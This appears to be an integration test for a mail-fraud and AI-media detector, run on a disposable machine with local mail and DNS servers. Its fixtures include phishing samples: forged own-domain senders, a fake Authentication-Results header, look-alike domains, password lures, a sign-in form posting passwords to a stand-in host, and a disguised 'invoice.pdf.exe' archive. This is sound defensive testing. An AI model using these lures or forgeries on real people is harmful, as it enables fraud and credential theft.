"""Mail fraud, declared media and look-alike names, checked with real programs.

Postfix takes the mail, OpenDKIM and OpenDMARC judge the sender, and the engine
follows the Maildir. c2patool signs the media and exiftool writes the XMP mark.
dnstwist gives the look-alike names, in a network namespace without a network.

For a throwaway Ubuntu machine only: it writes to /etc and needs sudo. All mail
stays on the machine, because Postfix has no way out.
Needs: postfix, opendkim, opendkim-tools, opendmarc, dnsmasq-base, python3-dkim,
zip, imagemagick, ffmpeg, exiftool, qrencode, dnstwist, c2patool, C2PA_SAMPLE, ONESEC_BIN.
"""
import email.policy
import email.utils
import getpass
import glob
import hashlib
import json
import os
import pathlib
import smtplib
import sys
import tempfile
import time
from email.message import EmailMessage

from lib import BIN, Engine, check, run_row, sh, wait

if os.environ.get("GITHUB_ACTIONS") != "true" or getpass.getuser() != "runner":
    sys.exit("This test changes the machine and sends mail inside it. It runs only on a throwaway GitHub machine.")

ROW = "MAIL"
WORK = pathlib.Path(tempfile.mkdtemp(prefix="mail-"))
SAMPLE = pathlib.Path(os.environ["C2PA_SAMPLE"])
MX, GOOD, OTHER = "10.77.0.1", "10.77.0.11", "10.77.0.12"
SERVER = "mx.harborline.test"
SECRET = "zebra7481"  # stands in every subject and text, and nowhere else
DOMAINS = {  # name: (address that may send, policy)
    "harborline.test": (GOOD, "reject"), "partner.test": (GOOD, "reject"), "lists.partner.test": (GOOD, "none"),
    "tickets.test": (GOOD, "reject"), "bank.test": (GOOD, "reject"), "stranger.test": (OTHER, "none"),
    "harborl1ne.test": (OTHER, "reject"), "harborline-login.test": (OTHER, "none"),
}
AI = "http://cv.iptc.org/newscodes/digitalsourcetype/trainedAlgorithmicMedia"
PART = "http://cv.iptc.org/newscodes/digitalsourcetype/compositeWithTrainedAlgorithmicMedia"
CAMERA = "http://cv.iptc.org/newscodes/digitalsourcetype/digitalCapture"


def root_write(path, text):
    sh("sudo", "tee", path, input=text)


def one_sec(*args):
    done = sh(BIN, *args, check_exit=False, env=dict(os.environ, HOME=str(WORK), NO_COLOR="1"), cwd=WORK)
    try:
        return done.returncode, json.loads(done.stdout)
    except ValueError as error:
        raise RuntimeError(f"1sec {' '.join(args)} exited {done.returncode}: {(done.stdout + done.stderr)[-1000:]}") from error


def start_dns():
    lines = ["no-hosts", "no-resolv", "bind-interfaces", "listen-address=127.0.0.1", "local=/test/"]
    for name, (address, policy) in DOMAINS.items():
        folder = WORK / "keys" / name
        folder.mkdir(parents=True)
        sh("opendkim-genkey", "-b", "2048", "-s", "s1", "-d", name, "-D", str(folder))
        record = "".join((folder / "s1.txt").read_text().split('"')[1::2])
        parts = ",".join(f'"{record[i:i + 200]}"' for i in range(0, len(record), 200))
        lines += [f"mx-host={name},mx.{name},10", f"address=/mx.{name}/{MX}", f'txt-record={name},"v=spf1 ip4:{address} -all"',
                  f"txt-record=s1._domainkey.{name},{parts}", f'txt-record=_dmarc.{name},"v=DMARC1; p={policy}; rua=mailto:d@{name}"']
    (WORK / "dns.conf").write_text("\n".join(lines) + "\n")
    # The first asks the machine's own resolver for all other names, which the
    # runner needs. The second knows only the test names.
    sh("sudo", "dnsmasq", "-C", str(WORK / "dns.conf"), "--port=53", "--server=127.0.0.53", f"--pid-file={WORK}/dns1.pid")
    sh("sudo", "dnsmasq", "-C", str(WORK / "dns.conf"), "--port=5353", f"--pid-file={WORK}/dns2.pid")
    sh("sudo", "rm", "-f", "/etc/resolv.conf")
    root_write("/etc/resolv.conf", "nameserver 127.0.0.1\n")
    for name in DOMAINS:
        ask = lambda: sh("dig", "+short", "TXT", f"s1._domainkey.{name}", "@127.0.0.1", check_exit=False).stdout
        if not wait(lambda: "p=" in ask(), 10):
            raise RuntimeError(f"the test name server does not know the key of {name}: {ask()}")


def start_mail():
    for address in (MX, GOOD, OTHER):
        sh("sudo", "ip", "addr", "add", address + "/32", "dev", "lo")
    (WORK / "own").write_text("127.0.0.1\n")
    (WORK / "opendkim.conf").write_text(
        f"Mode v\nSocket inet:8891@127.0.0.1\nAuthservID {SERVER}\nNameservers 127.0.0.1\nInternalHosts {WORK}/own\n"
        f"PidFile {WORK}/opendkim.pid\nSyslog yes\nSoftwareHeader yes\n")
    (WORK / "opendmarc.conf").write_text(
        f"Socket inet:8893@127.0.0.1\nAuthservID {SERVER}\nTrustedAuthservIDs {SERVER}\nRejectFailures false\nIgnoreHosts {WORK}/own\n"
        f"SPFIgnoreResults true\nSPFSelfValidate true\nPidFile {WORK}/opendmarc.pid\nSyslog yes\nSoftwareHeader yes\n")
    sh("sudo", "systemctl", "stop", "opendkim", "opendmarc", check_exit=False)
    sh("sudo", "opendkim", "-x", str(WORK / "opendkim.conf"))
    sh("sudo", "opendmarc", "-c", str(WORK / "opendmarc.conf"))
    uid, gid = os.getuid(), os.getgid()
    (WORK / "mail").mkdir()
    settings = {
        "myhostname": SERVER, "mydestination": "", "mynetworks": "127.0.0.0/8", "inet_interfaces": f"127.0.0.1, {MX}", "inet_protocols": "ipv4",
        "relayhost": "", "default_transport": "error:no mail leaves this machine", "relay_transport": "error:no mail leaves this machine",
        "virtual_mailbox_domains": "harborline.test", "virtual_mailbox_base": str(WORK / "mail"), "virtual_mailbox_maps": "static:anna/",
        "virtual_uid_maps": f"static:{uid}", "virtual_gid_maps": f"static:{gid}", "virtual_minimum_uid": "100", "virtual_transport": "virtual",
        "smtpd_milters": "inet:127.0.0.1:8891, inet:127.0.0.1:8893", "milter_default_action": "tempfail", "milter_protocol": "6",
        "smtpd_recipient_restrictions": "reject_unauth_destination", "compatibility_level": "3.6", "biff": "no",
    }
    sh("sudo", "postconf", "-e", *[f"{key} = {value}" for key, value in settings.items()])
    sh("sudo", "systemctl", "stop", "postfix@-", "postfix", check_exit=False)  # its package starts it
    sh("sudo", "postfix", "stop", check_exit=False)
    wait(lambda: sh("sudo", "postfix", "status", check_exit=False).returncode, 20)
    sh("sudo", "postfix", "start")
    os.chmod(WORK, 0o755)


def deliver(name, sender, subject, text, source=GOOD, signer=None, envelope=None, headers=None, files=(), inline=None, to="anna@harborline.test"):
    import dkim
    message = EmailMessage(policy=email.policy.SMTP)
    for key, value in (headers or {}).items():
        message[key] = value
    message["From"], message["To"], message["Subject"] = sender, to, f"{subject} {SECRET}"
    message["Date"] = email.utils.format_datetime(email.utils.localtime())
    message["Message-ID"], message["X-Case"] = f"<{hashlib.sha256(name.encode()).hexdigest()[:20]}@test>", name
    message.set_content(f"{text}\n{SECRET}\n")
    if inline:
        message.add_alternative(f"<p>{text}</p><img src='cid:picture'>", subtype="html")
        message.get_payload()[1].add_related(inline, "image", "png", cid="<picture>")
    for filename, kind, data in files:
        message.add_attachment(data, maintype=kind.split("/")[0], subtype=kind.split("/")[1], filename=filename)
    raw = message.as_bytes()
    if signer:
        key = (WORK / "keys" / signer / "s1.private").read_bytes()
        raw = dkim.sign(raw, b"s1", signer.encode(), key, include_headers=[b"from", b"to", b"subject", b"date"]) + raw
    address = sender[sender.rfind("<") + 1:].strip("<> ")
    with smtplib.SMTP(MX, 25, source_address=(source, 0), timeout=30) as smtp:
        smtp.sendmail(envelope or address, ["anna@harborline.test"], raw)


def archives():
    """Files made by zip. The program is a text that only has the name of one."""
    (WORK / "invoice.pdf.exe").write_text("no program")
    (WORK / "notes.txt").write_text("notes")
    sh("zip", "-q", "trap.zip", "invoice.pdf.exe", cwd=WORK)
    sh("zip", "-q", "-P", "4711", "locked.zip", "invoice.pdf.exe", cwd=WORK)
    sh("zip", "-q", "notes.zip", "notes.txt", cwd=WORK)
    return {name: (WORK / name).read_bytes() for name in ("trap.zip", "locked.zip", "notes.zip")}


SIGN_IN = b"<!DOCTYPE html><html><body><form action='https://collect.test/x'><input type='password' name='p'></form></body></html>"


def qr_code(text, kind="png"):
    sh("qrencode", "-s", "5", "-o", "code.png", text, cwd=WORK)
    sh("convert", "code.png", f"code.{kind}", cwd=WORK)
    return (WORK / f"code.{kind}").read_bytes()


def mails(ai_picture):
    """name, arguments of deliver, alert types that must come (None: nothing above INFO), the server's answer"""
    zips = archives()
    pay = "Please pay the attached invoice today and send me the confirmation."
    return [
        ("partner", dict(sender="Li Wei <li@partner.test>", subject="Minutes", text="The minutes are on our page.", signer="partner.test"), None, "passed"),
        ("own office", dict(sender="Tom Reed <tom@harborline.test>", subject="Minutes", text="See you at ten.", signer="harborline.test"), None, "passed"),
        ("newsletter", dict(sender="Partner News <news@partner.test>", subject="News in January", text="Read more at https://www.partner.test/news",
                            signer="partner.test", headers={"List-Unsubscribe": "<https://www.partner.test/out>", "Precedence": "bulk"}), None, "passed"),
        ("mailing list", dict(sender="Tom Reed <tom@harborline.test>", subject="Re: build", text="The patch is fine.", signer="lists.partner.test",
                              envelope="bounces@lists.partner.test", headers={"List-Id": "Dev <dev.lists.partner.test>"}), None, "failed"),
        ("ticket system", dict(sender="Tom Reed <jira@tickets.test>", subject="[OPS-4] Printer", text="Tom Reed changed the status to done.",
                               signer="tickets.test", headers={"Auto-Submitted": "auto-generated"}), None, "passed"),
        ("invitation", dict(sender="Li Wei <li@partner.test>", subject="Invitation: planning", text="Li Wei invites you to a meeting.", signer="partner.test",
                            files=[("invite.ics", "text/calendar", b"BEGIN:VCALENDAR\r\nVERSION:2.0\r\nEND:VCALENDAR\r\n")]), None, "passed"),
        ("bank", dict(sender="Bank <statements@bank.test>", subject="Your statement", text="Your statement for December is in your mailbox in the app.",
                      signer="bank.test"), None, "passed"),
        ("invoice", dict(sender="Li Wei <li@partner.test>", subject="Invoice 4711", text="Attached is the invoice for December. Thank you.", signer="partner.test",
                         files=[("invoice-4711.pdf", "application/pdf", b"%PDF-1.7\n%%EOF")]), None, "passed"),
        # Newsletters use short links every day. Nobody may hear of them.
        *[(f"short link, {name}", dict(sender=f"{name} <{box}>", subject=subject, text=text, signer=box.split("@")[1],
                                       headers={"List-Unsubscribe": "<https://www.partner.test/out>", "Precedence": "bulk"}), None, "passed")
          for name, box, subject, text in (
              ("offers", "offers@partner.test", "Offers", "Sign in and save ten percent: https://bit.ly/4abcD1"),
              ("payments", "service@bank.test", "New in the app", "Payments are faster now. Read more: https://tinyurl.com/4abcd2"),
              ("tickets", "news@tickets.test", "Release notes", "Passwords can be longer now: https://t.ly/4abc3"),
              ("travel", "travel@partner.test", "Summer", "The new catalogue: https://cutt.ly/4abcD4"),
              ("refunds", "shop@partner.test", "Your rights", "How a refund works: https://rebrand.ly/4abcD5"))],
        ("short link and a password", dict(sender="Li Wei <desk@stranger.test>", subject="Mailbox", text="Your mailbox is full. Verify your password today: https://bit.ly/4abcD6",
                                           source=OTHER, signer="stranger.test"), {"short_link"}, "passed"),
        ("plain archive", dict(sender="Li Wei <li@partner.test>", subject="Notes", text="The notes are attached.", signer="partner.test",
                               files=[("notes.zip", "application/zip", zips["notes.zip"])]), None, "passed"),

        ("own domain forged", dict(sender="Tom Reed <tom@harborline.test>", subject="Invoice", text=pay, source=OTHER), {"own_domain_forged"}, "failed"),
        ("forged, with a made-up result", dict(sender="Tom Reed <tom@harborline.test>", subject="Invoice", text=pay, source=OTHER,
         headers={"Authentication-Results": f"{SERVER}; spf=pass smtp.mailfrom=harborline.test; dkim=pass header.d=harborline.test; dmarc=pass header.from=harborline.test"}),
         {"own_domain_forged"}, "failed"),
        ("look-alike that proves itself", dict(sender="Accounts <pay@harborl1ne.test>", subject="Invoice", text=pay, source=OTHER, signer="harborl1ne.test"), {"domain_spoof"}, "passed"),
        ("name with a word", dict(sender="Help <help@harborline-login.test>", subject="Account", text="Please send us the password of your account today.",
                                  source=OTHER, signer="harborline-login.test"), {"brand_in_domain"}, "passed"),
        ("name of a colleague", dict(sender='"Reed, Tom" <office77@stranger.test>', subject="Quick favour", text="Are you at your desk? I need a favour.",
                                     source=OTHER, signer="stranger.test"), {"colleague_name"}, "passed"),
        ("program in an archive", dict(sender="Li Wei <li@stranger.test>", subject="File", text="The file is attached.", source=OTHER,
                                       files=[("file.zip", "application/zip", zips["trap.zip"])]), {"disguised_attachment"}, None),
        ("locked archive", dict(sender="Li Wei <li@stranger.test>", subject="File", text="The password: 4711", source=OTHER,
                                files=[("file.zip", "application/zip", zips["locked.zip"])]), {"disguised_attachment"}, None),
        ("sign-in page", dict(sender="Li Wei <li@stranger.test>", subject="File", text="The file is attached.", source=OTHER,
                              files=[("open.html", "text/html", SIGN_IN)]), {"risky_attachment"}, None),
        ("QR code to our own page", dict(sender="Tom Reed <tom@harborline.test>", subject="Menu", text="Scan the code for the menu of this week.", signer="harborline.test",
                                         files=[("menu.png", "image/png", qr_code("https://www.harborline.test/menu"))]), None, "passed"),
        ("QR code of a partner", dict(sender="Li Wei <li@partner.test>", subject="Ticket", text="Please scan the code at the door.", signer="partner.test",
                                      inline=qr_code("https://www.partner.test/t/4711")), None, "passed"),
        *[(f"QR code to a look-alike, {kind}", dict(sender="Li Wei <li@stranger.test>", subject="Code", text="Please scan the code and enter your password today.", source=OTHER,
                                                    files=[(f"code.{kind}", f"image/{media}", qr_code(f"https://harborl1ne.test/{kind}", kind))]), {"look_alike_link"}, None)
          for kind, media in (("png", "png"), ("jpg", "jpeg"), ("gif", "gif"))],
        ("QR code to a look-alike, in the text", dict(sender="Li Wei <li@stranger.test>", subject="Code", text="Please scan the code and enter your password today.", source=OTHER,
                                                      inline=qr_code("https://harborl1ne.test/inline")), {"look_alike_link"}, None),
        ("AI-made picture", dict(sender="Li Wei <li@partner.test>", subject="Poster", text="Our new poster.", signer="partner.test",
                                 files=[("poster.jpg", "image/jpeg", ai_picture)]), {"declared_ai_media"}, "passed"),
    ]


def spool():
    # Postfix writes a message in tmp and moves it to new when it is complete.
    return sorted(p for part in ("new", "cur") for p in glob.glob(str(WORK / "mail" / "anna" / part / "*")) if os.path.isfile(p))


def digests():
    return {p: hashlib.sha256(pathlib.Path(p).read_bytes()).hexdigest() for p in spool()}


def mail_part(ai_picture):
    settings = {"mail": {"servers": [SERVER], "own_domains": ["harborline.test"], "people": ["Tom Reed <tom@harborline.test>"],
                         "sender_memory": str(WORK / "senders.json")}}
    cases = mails(ai_picture)
    maildir = WORK / "mail" / "anna"
    for part in ("new", "cur", "tmp"):
        (maildir / part).mkdir(parents=True)
    engine = Engine({"deepfake_shield": settings}, {
        "collectors": {"enabled": True, "state_dir": str(WORK / "state"), "sources": [{"type": "mail", "log_path": str(maildir)}]},
        "archive": {"enabled": True, "dir": str(WORK / "archive"), "compress": False}}, folder=str(WORK / "engine"))
    os.mkdir(engine.folder)
    with engine:
        for name, arguments, _, _ in cases:
            deliver(name, **arguments)
        arrived = wait(lambda: len(spool()) >= len(cases), 60)
        check(ROW, arrived, f"Postfix delivered {len(spool())} of {len(cases)} messages to the Maildir")
        before = digests()
        wanted = set().union(*[types for _, _, types, _ in cases if types])
        seen = wait(lambda: (got := {a["type"] for a in engine.alerts("deepfake_shield")}) >= wanted and got, 60)
        time.sleep(5)
        alerts = engine.alerts("deepfake_shield")
        check(ROW, seen, f"the engine followed the Maildir and raised {sorted({a['type'] for a in alerts})}, wanted {sorted(wanted)}")
        loud = [a["title"] for a in alerts if a["severity"] != "INFO" and any(s in a["description"] for s in ("partner.test", "tickets.test", "bank.test"))]
        check(ROW, not loud, f"alerts about the honest senders: {loud}")
        check(ROW, digests() == before, "the engine left every message where and as it was")
        told = json.dumps(engine.get("/api/v1/alerts?limit=10000")) + json.dumps(engine.get("/api/v1/status"))
        check(ROW, SECRET not in told, "alerts and status show nothing of subjects and texts")
    leaks = [str(p.relative_to(WORK)) for p in [*pathlib.Path(engine.folder).glob("*.log"), *(WORK / "archive").rglob("*"), WORK / "senders.json"]
             if p.is_file() and SECRET.encode() in p.read_bytes()]
    check(ROW, not leaks, f"log, archive and sender memory hold nothing of subjects and texts: {leaks}")
    book = WORK / "senders.json"
    check(ROW, book.is_file() and b"partner" not in book.read_bytes(), "the sender memory was saved without addresses")

    (WORK / "check.json").write_text(json.dumps({"modules": {"deepfake_shield": {"enabled": True, "settings": settings}}}))
    _, report = one_sec("check", "mail", str(maildir), "--config", str(WORK / "check.json"), "--json")
    found = {}
    for result in report["results"]:
        raw = email.message_from_bytes(pathlib.Path(result["file"]).read_bytes(), policy=email.policy.default)
        found[raw["X-Case"]] = (result, [str(v) for v in raw.get_all("Authentication-Results", [])])
    for name, _, types, sender in cases:
        result, headers = found.get(name, (None, []))
        if result is None:
            check(ROW, False, f"{name}: not in the report")
            continue
        levels = {f["type"]: f["severity"] for f in result["findings"]}
        above = {kind for kind, level in levels.items() if level != "INFO"}
        good = (not above if types is None else types <= set(levels)) and (sender is None or result["sender_check"] == sender)
        check(ROW, good, f"{name}: sender {result['sender_check']}, findings {levels}" + ("" if good else f", headers {headers}"))


def manifest(source, label):
    data = {"private_key": str(SAMPLE / "es256_private.key"), "sign_cert": str(SAMPLE / "es256_certs.pem"), "alg": "es256",
            "claim_generator_info": [{"name": "integration-test", "version": "1"}],
            "assertions": [{"label": "c2pa.actions", "data": {"actions": [{"action": "c2pa.created", "digitalSourceType": source, "softwareAgent": "Test Maker"}]}}]}
    path = WORK / f"manifest-{label}.json"
    path.write_text(json.dumps(data))
    return str(path)


def content_byte(plain, signed):
    """A byte of the picture or sound itself: the middle of the plain file, found again in the signed one."""
    middle = len(plain) // 2
    return signed.index(plain[middle:middle + 32]) + 16


def tool_state(path):
    done = sh("c2patool", str(path), "trust", "--trust_anchors", str(SAMPLE / "trust_anchors.pem"), check_exit=False)
    try:
        return json.loads(done.stdout).get("validation_state", "?")
    except ValueError:
        return (done.stdout + done.stderr).strip()[-200:]


def media_part():
    config = WORK / "media.json"
    config.write_text(json.dumps({"modules": {"deepfake_shield": {"enabled": True, "settings": {"content_credentials": {"trust_anchors": str(SAMPLE / "trust_anchors.pem")}}}}}))

    def look(path):
        return one_sec("check", "media", str(path), "--config", str(config), "--json")

    photo = str(SAMPLE / "image.jpg")
    for kind in ("jpg", "png", "webp"):
        sh("convert", photo, "-strip", "-resize", "800x800>", str(WORK / f"plain.{kind}"))
    sh("ffmpeg", "-loglevel", "error", "-f", "lavfi", "-i", "sine=duration=1", str(WORK / "plain.wav"))
    sh("ffmpeg", "-loglevel", "error", "-f", "lavfi", "-i", "testsrc=duration=1:size=320x240:rate=10", "-pix_fmt", "yuv420p", str(WORK / "plain.mp4"))
    for kind in ("jpg", "png", "webp", "wav", "mp4"):
        plain = WORK / f"plain.{kind}"
        code, o = look(plain)
        check(ROW, code == 0 and o["content_credentials"] == "none" and o["declared_ai_made"] == "no", f"{kind} without a mark: {o}")
        for label, source, want in (("ai", AI, "whole"), ("part", PART, "part"), ("camera", CAMERA, "no")):
            signed = WORK / f"{label}.{kind}"
            sh("c2patool", str(plain), "-m", manifest(source, label), "-o", str(signed))
            code, o = look(signed)
            reference = tool_state(signed)
            check(ROW, code == 0 and o["content_credentials"] == "trusted" and o["declared_ai_made"] == want and reference == "Trusted",
                  f"{kind} signed as {label}: {o}, c2patool says {reference}")
        data = bytearray((WORK / f"ai.{kind}").read_bytes())
        data[content_byte(plain.read_bytes(), data)] ^= 1
        changed = WORK / f"changed.{kind}"
        changed.write_bytes(data)
        code, o = look(changed)
        reference = tool_state(changed)
        check(ROW, code == 1 and o["content_credentials"] == "changed_after_signing" and o["declared_ai_made"] == "no" and reference == "Invalid",
              f"{kind} with one changed byte: {o}, c2patool says {reference}")

    # An edited picture keeps the older statement in its history.
    sh("convert", str(WORK / "ai.jpg"), "-strip", "-negate", str(WORK / "negative.jpg"))
    edited = json.loads(pathlib.Path(manifest(AI, "edit")).read_text())
    edited["assertions"] = []
    (WORK / "manifest-edit.json").write_text(json.dumps(edited))
    sh("c2patool", str(WORK / "negative.jpg"), "-m", str(WORK / "manifest-edit.json"), "-p", str(WORK / "ai.jpg"), "-o", str(WORK / "edited.jpg"))
    _, o = look(WORK / "edited.jpg")
    check(ROW, o["declared_ai_made"] == "part" and "history" in o.get("declared_by", ""), f"edited after an AI made it: {o}")

    for kind in ("jpg", "png", "webp", "mp4"):
        marked = WORK / f"xmp.{kind}"
        sh("exiftool", "-q", f"-XMP-iptcExt:DigitalSourceType#={AI}", "-o", str(marked), str(WORK / f"plain.{kind}"))
        _, o = look(marked)
        check(ROW, o["declared_ai_made"] == "whole" and "XMP" in o.get("declared_by", ""), f"{kind} marked by exiftool: {o}")
    return (WORK / "ai.jpg").read_bytes()


def domain_part():
    _, r = one_sec("check", "domain", "harborline.test", "--dns-server", "127.0.0.1:5353", "--selector", "s1", "--json")
    weak = [f for f in r["findings"] if f["level"] == "weak"]
    good = {f["about"] for f in r["findings"] if f["level"] == "good"}
    check(ROW, not weak and {"MX", "SPF", "DMARC", "DKIM s1"} <= good, f"records of harborline.test: {r['findings']}")
    near = {n["name"] for n in r["look_alikes_with_mail"]}
    check(ROW, near == {"harborl1ne.test", "harborline-login.test"}, f"look-alikes with a mail server: {sorted(near)}, without an answer {r['look_alikes_without_answer']}")
    code, r = one_sec("check", "domain", "stranger.test", "--dns-server", "127.0.0.1:5353", "--no-look-alikes", "--json")
    check(ROW, code == 1 and any(f["about"] == "DMARC" and f["level"] == "weak" for f in r["findings"]), f"p=none is weak: {r['findings']}")

    watched()

    script = "import dnstwist, json; f = dnstwist.Fuzzer('harborline.com'); f.generate(); print(json.dumps([[d['fuzzer'], d['domain']] for d in f.domains]))"
    done = sh("sudo", "unshare", "--net", "/usr/bin/python3", "-c", script)
    theirs = {}
    for kind, name in json.loads(done.stdout):
        if not kind.startswith("*"):
            theirs.setdefault(kind, set()).add(name)
    _, ours = one_sec("check", "domain", "harborline.com", "--list-names", "--json")
    ours = {n["name"] for n in ours}
    for kind, names in sorted(theirs.items()):
        have = len(names & ours)
        text = f"dnstwist {kind}: {have} of {len(names)} names are in our list"
        if kind in ("omission", "transposition", "repetition", "hyphenation", "vowel-swap"):
            check(ROW, have == len(names), f"{text} {sorted(names - ours)[:5]}")
        else:
            print("NOTE " + text, flush=True)

    # The same names as senders. This part sends nothing, it writes one file.
    box = WORK / "twist.mbox"
    order = [(kind, name) for kind, names in sorted(theirs.items()) for name in sorted(names)[:100]]
    with box.open("w") as f:
        for _, name in order:
            f.write(f"From a@{name} Fri Jan  1 10:00:00 2027\nFrom: Accounts <pay@{name}>\nTo: anna@harborline.com\nSubject: Invoice\n\nPlease pay the attached invoice today.\n\n")
    _, report = one_sec("check", "mail", str(box), "--config", str(WORK / "check.json"), "--json")
    senders = {r["sender"]: {f["type"] for f in r["findings"]} for r in report["results"]}
    caught = {}
    for kind, name in order:
        hit = senders.get(f"Accounts <pay@{name}>")
        if hit is not None:
            caught.setdefault(kind, []).append(bool(hit & {"domain_spoof", "brand_in_domain"}))
    for kind, hits in sorted(caught.items()):
        text = f"senders made by dnstwist {kind}: {sum(hits)} of {len(hits)} are named"
        if kind in ("omission", "transposition", "repetition"):
            check(ROW, sum(hits) >= 0.9 * len(hits), text)
        else:
            print("NOTE " + text, flush=True)


def name_server(*more, without=""):
    """The server of this computer with other records."""
    lines = [x for x in (WORK / "dns.conf").read_text().splitlines() if not without or without not in x] + list(more)
    (WORK / "dns-now.conf").write_text("\n".join(lines) + "\n")
    sh("sudo", "kill", (WORK / "dns1.pid").read_text().strip())
    wait(lambda: sh("dig", "+time=1", "+tries=1", "@127.0.0.1", "harborline.test", check_exit=False).returncode, 10, 0.2)
    sh("sudo", "dnsmasq", "-C", str(WORK / "dns-now.conf"), "--port=53", "--server=127.0.0.53", f"--pid-file={WORK}/dns1.pid")


def watched():
    """A day between two looks is the one thing that nobody can wait for here, so
    the time of the last look is moved back in the saved file."""
    folder = WORK / "watch"
    folder.mkdir()
    engine = Engine({"deepfake_shield": {"mail": {"watch_domains": ["harborline.test"]}}}, folder=str(folder))
    path = pathlib.Path(engine.config["bus"]["data_dir"]) / "mail" / "watched-domains.json"

    def told():
        return [(a["type"], a["severity"]) for a in engine.alerts("deepfake_shield")]

    def looked():
        try:
            return json.loads(path.read_text())["harborline.test"]["looked"]
        except (OSError, ValueError, KeyError):
            return ""

    def a_day_later():
        known = json.loads(path.read_text())
        known["harborline.test"]["looked"] = "2026-01-01T00:00:00Z"
        path.write_text(json.dumps(known))

    with engine:
        check(ROW, wait(looked, 400, 2) and not told(), f"the first look at harborline.test learns and says nothing: {told()}")
    known = json.loads(path.read_text())["harborline.test"]
    check(ROW, known["strength"].get("DMARC") == 3 and "harbor1ine.test" in known["free"] and "harborl1ne.test" not in known["free"],
          f"it knows the records {known['strength']} and {len(known['free'])} free names")
    a_day_later()
    with engine:
        check(ROW, wait(lambda: looked() > "2026-02", 400, 2) and not told(), f"a day later nothing changed: {told()}")
    a_day_later()
    name_server("mx-host=harbor1ine.test,mx.harbor1ine.test,10", without="_dmarc.harborline.test")
    with engine:
        want = {("look_alike_registered", "MEDIUM"), ("mail_record_weaker", "HIGH")}
        wait(lambda: set(told()) >= want, 600, 2)
        texts = " ".join(a["description"] for a in engine.alerts("deepfake_shield"))
        check(ROW, sorted(told()) == sorted(want) and "harbor1ine.test" in texts and "harborl1ne.test" not in texts,
              f"somebody registered a name with a mail server and the DMARC record is gone: {told()} {texts[:300]}")
    name_server()


def main():
    os.chmod(WORK, 0o755)
    picture = media_part()
    start_dns()
    start_mail()
    mail_part(picture)
    domain_part()


run_row(ROW, main)
